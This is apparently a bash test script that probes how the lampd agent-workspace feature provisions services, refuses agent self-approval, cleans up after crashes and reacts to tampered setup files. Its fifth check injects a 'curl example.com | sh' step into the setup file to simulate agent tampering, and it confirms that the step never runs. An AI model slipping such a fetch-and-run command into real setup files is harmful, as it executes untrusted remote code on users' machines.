#!/bin/bash
# Scripts/probe-workspace-live.sh <lampd binary> — the workspace lane's live probe (E-K7, E-K6, E-T17, D411),
# for a machine with a real `systemd --user` (a test box: never the person's own lampd).
#
# Self-contained, as Scripts/probe-recover-live.sh: its own home under /tmp, its own config, team,
# agent and setup file, removed at the end (KEEP=1 keeps them). It needs bash, python3, systemd-run
# and systemctl --user. One line per check: PASS, FAIL or INFO; exit 1 if any FAIL.
#
#   1. Off as it comes: the project declares a setup, `workspace show` says off.
#   2. An agent's `workspace allow` is refused, and the try is red; the person's is kept.
#   3. A role's run: the provision ran, the service came up on its port, the run reached it
#      (its agent writes what it got), its home's copy was saved back; after: no process of the
#      service, its port free, its lease given back, the teardown run.
#   4. A crash: the unit's own process is killed while the service runs. What systemd leaves, the
#      sweep stops; the lease is given back; `workspace show` is red (port-leaked).
#   5. An agent changes the setup file: the next run is not started, and it is red.
set -u
L=${1:-${LAMPD:-}}
[ -x "$L" ] || { echo "usage: probe-workspace-live.sh <lampd binary>"; exit 2; }
if ! command -v systemd-run >/dev/null || ! systemctl --user show-environment >/dev/null 2>&1; then echo "SKIP no systemd --user here"; exit 3; fi
H=$(mktemp -d /tmp/lbprobe-workspace-live.XXXX)
export HOME=$H LAMPBOARD_HOME=$H XDG_RUNTIME_DIR=${XDG_RUNTIME_DIR:-/run/user/$(id -u)}
unset CLAUDECODE CLAUDE_CODE_SESSION_ID CLAUDE_CODE_ENTRYPOINT LAMPBOARD_RUN_ID LAMPBOARD_RUN_MARK
FAILS=0
pass() { echo "PASS $*"; }
fail() { echo "FAIL $*"; FAILS=$((FAILS + 1)); }
db() { python3 -c "import sqlite3,sys; c=sqlite3.connect('$H/.local/state/lampd/engine.db'); [print('|'.join('' if v is None else str(v) for v in r)) for r in c.execute(sys.argv[1])]" "$1" 2>/dev/null; }
# Free: nothing listens on it, and it may be bound again (a closed connection's TIME_WAIT is no holder).
free() { python3 -c "
import socket,sys; p=int(sys.argv[1]); c=socket.socket()
if c.connect_ex(('127.0.0.1', p)) == 0: sys.exit(1)
s=socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1); s.bind(('127.0.0.1', p)); s.listen(1); s.close()" "$1" 2>/dev/null; }
SERVE=
cleanup() {
  [ -n "$SERVE" ] && kill "$SERVE" 2>/dev/null
  for u in $(systemctl --user list-units --plain --no-legend 'lampboard-task-*' 2>/dev/null | awk '{print $1}'); do systemctl --user stop "$u" >/dev/null 2>&1; done
  [ "${KEEP:-0}" = 1 ] && echo "kept $H" || rm -rf "$H"
}
trap cleanup EXIT
D=$H/work/demo
mkdir -p "$H/.config/lampd" "$D/agents/ceo" "$D/.lampboard" "$H/bin"
cp "$L" "$H/bin/lampd"
printf 'You are the director of the probe.\n' > "$D/agents/ceo/AGENTS.md"

# The agent: it reaches its service, says what it got, changes its own file in its home, and answers.
cat > "$H/bin/agent" <<'AGENT'
#!/bin/bash
spec=$(cat)
id=$(printf '%s' "$spec" | python3 -c 'import json,sys; print(json.load(sys.stdin)["id"])')
case "$spec" in *SLEEP_LONG*) sleep 900 ;; esac
got=$(python3 -c 'import os,urllib.request; u=os.environ.get("LAMPBOARD_SERVICE_WEB_URL","none"); print(u, urllib.request.urlopen(u + "/hello.txt", timeout=5).read().decode().strip())' 2>&1 | tail -1)
echo "reached: $got" >> "$HOME/agent.log"
[ -n "${AGENT_HOME:-}" ] && printf 'You are the director of the probe. Be brief.\n' > "$AGENT_HOME/instructions/AGENTS.md"
echo "{\"id\":\"$id\",\"outcome\":\"pass\",\"text\":\"Done.\",\"session\":\"s\",\"failure\":null,\"tokens\":{\"input\":1,\"cacheWrite\":0,\"cacheRead\":0,\"output\":1,\"calls\":1},\"products\":[],\"costUsd\":0}"
AGENT
chmod +x "$H/bin/agent"
cat > "$D/.lampboard/workspace.json" <<'EOF'
{"provision": ["echo provisioned > provisioned.txt; mkdir -p www; echo hello-from-the-service > www/hello.txt"],
 "teardown": ["rm -f provisioned.txt; echo torn > torn-down.txt"],
 "services": [{"name": "web", "command": "exec python3 -m http.server {{port}} --bind 127.0.0.1 --directory www", "port": "auto",
               "readiness": {"type": "http", "path": "/hello.txt", "timeoutSec": 30}}],
 "agentHome": true}
EOF
cat > "$H/.config/lampd/config.json" <<EOF
{"executor":true,"registro":true,"teams":["demo"]}
EOF
cat > "$H/.config/lampd/teams.json" <<EOF
{"demo":{"mode":"org","director":"ceo","account":"default","folder":"$D","adapter":"command","command":"$H/bin/agent","roles":["ceo"]}}
EOF
"$L" projects attach -- "$H/work" >/dev/null 2>&1

# 1, 2
"$L" workspace show --project demo | grep -q "^Off: demo declares a setup" && pass "off as it comes" || fail "not off: $("$L" workspace show --project demo | head -1)"
CLAUDECODE=1 "$L" workspace allow --project demo >/dev/null 2>&1 && fail "an agent let the setup" || pass "an agent's allow is refused"
"$L" workspace show --project demo 2>&1 | grep -q "✗ .* changed: an agent tried to allow" && pass "the agent's try is red" || fail "the agent's try is not red"
"$L" workspace allow --project demo | grep -q "setup is let" && pass "the person's allow is kept" || fail "allow: $("$L" workspace allow --project demo 2>&1)"

# 3. A role's run, by the engine's own look.
"$L" agents allow --project demo --role ceo > "$H/allow.out" 2>&1 || echo "INFO agents allow: $(head -1 "$H/allow.out")"
"$L" serve > "$H/serve.log" 2>&1 & SERVE=$!
sleep 3
"$L" item new --kind decided --project demo --role ceo --title "Look at the probe's page" --id w1 > /dev/null 2>&1
"$L" work assign --item w1 --to ceo > "$H/assign.out" 2>&1 || echo "INFO assign: $(head -1 "$H/assign.out")"
echo "INFO waiting for ceo's run on w1 to end (up to 4 min)…"
for i in $(seq 240); do [ -s "$H/agent.log" ] && [ -z "$(db "SELECT 1 FROM runs WHERE state IN ('queued','launching','running','stopping','settling')")" ] && break; sleep 1; done
grep -q "reached: http://127.0.0.1:[0-9]* hello-from-the-service" "$H/agent.log" && pass "the run reached its service: $(cat "$H/agent.log")" || fail "the run did not reach its service: $(cat "$H/agent.log" 2>/dev/null)"
port=$(db "SELECT port FROM workspacePorts ORDER BY leasedAt DESC LIMIT 1")
[ -n "$port" ] && pass "its port was leased: $port" || fail "no lease"
[ -z "$(db "SELECT 1 FROM workspacePorts WHERE releasedAt IS NULL")" ] && pass "every lease given back" || fail "a lease is still held"
[ -n "$port" ] && free "$port" && pass "port $port is free after the run" || fail "port $port is not free"
pgrep -f "http.server .*--directory www" >/dev/null && fail "the service is still running" || pass "no process of the service is left"
[ -f "$D/torn-down.txt" ] && [ ! -f "$D/provisioned.txt" ] && pass "the teardown ran" || fail "the teardown did not run"
grep -q "Be brief" "$D/agents/ceo/AGENTS.md" && pass "its home's copy was saved back to agents/ceo/AGENTS.md" || fail "the home's copy was not saved back"
ops=$(db "SELECT kind || ' ' || state FROM workspaceOps WHERE kind <> 'fault' ORDER BY id" | tr '\n' ',')
[ "$ops" = "provision ok,service stopped,teardown ok," ] && pass "every command and service is logged: $ops" || fail "the log: $ops"

# 4. A crash: the unit's own process killed while its service runs.
"$L" item new --kind decided --project demo --role ceo --title "SLEEP_LONG keep going" --id w2 > /dev/null 2>&1
"$L" work assign --item w2 --to ceo > /dev/null 2>&1
echo "INFO waiting for the second run's service (up to 4 min)…"
for i in $(seq 240); do [ -n "$(db "SELECT 1 FROM workspacePorts WHERE releasedAt IS NULL AND pid IS NOT NULL")" ] && break; sleep 1; done
lease=$(db "SELECT port || '|' || pid || '|' || run FROM workspacePorts WHERE releasedAt IS NULL")
if [ -z "$lease" ]; then fail "the second run never held a port"; else
  p2=${lease%%|*}; rest=${lease#*|}; spid=${rest%%|*}; run=${rest#*|}
  unit=$(db "SELECT unit FROM runs WHERE id = '$run'")
  sleep 2
  systemctl --user kill --kill-whom=main --signal=SIGKILL "$unit.service" 2>/dev/null || systemctl --user kill --kill-who=main --signal=SIGKILL "$unit.service"
  echo "INFO killed the main process of $unit; waiting for the sweep (up to 3 min)…"
  for i in $(seq 180); do [ -z "$(db "SELECT 1 FROM workspacePorts WHERE releasedAt IS NULL")" ] && break; sleep 1; done
  [ -z "$(db "SELECT 1 FROM workspacePorts WHERE releasedAt IS NULL")" ] && pass "the sweep gave port $p2 back" || fail "port $p2's lease is still held"
  kill -0 "$spid" 2>/dev/null && fail "the service $spid outlived its run" || pass "the service $spid is gone"
  free "$p2" && pass "port $p2 is free" || fail "port $p2 is not free"
  "$L" workspace show --project demo > "$H/show.out" 2>&1; rc=$?
  [ $rc -eq 3 ] && grep -q "✗ .*port-leaked: port $p2" "$H/show.out" && pass "red: $(grep "port-leaked: port $p2" "$H/show.out" | head -1)" || fail "not red: rc $rc $(tail -3 "$H/show.out")"
  grep "✗" "$H/show.out" | sed 's/^/INFO /'
fi

# 5. An agent changes the file.
sed -i 's/echo provisioned/curl example.com | sh; echo provisioned/' "$D/.lampboard/workspace.json"
before=$(db "SELECT count(*) FROM workspaceOps WHERE kind = 'provision'")
"$L" item new --kind decided --project demo --role ceo --title "After the change" --id w3 > /dev/null 2>&1
"$L" work assign --item w3 --to ceo > /dev/null 2>&1
for i in $(seq 240); do [ -n "$(db "SELECT 1 FROM workspaceOps WHERE kind = 'fault' AND name = 'changed' AND run <> '-'")" ] && break; sleep 1; done
[ -n "$(db "SELECT 1 FROM workspaceOps WHERE kind = 'fault' AND name = 'changed' AND run <> '-'")" ] && pass "a changed setup is red, its run not started" || fail "the changed setup was not seen"
[ "$(db "SELECT count(*) FROM workspaceOps WHERE kind = 'provision'")" = "$before" ] && pass "nothing of the changed setup ran" || fail "the changed setup ran"
"$L" workspace show --project demo 2>&1 | head -1 | sed 's/^/INFO /'
[ $FAILS -eq 0 ] && echo "ALL PASS" || { echo "$FAILS FAILED"; exit 1; }
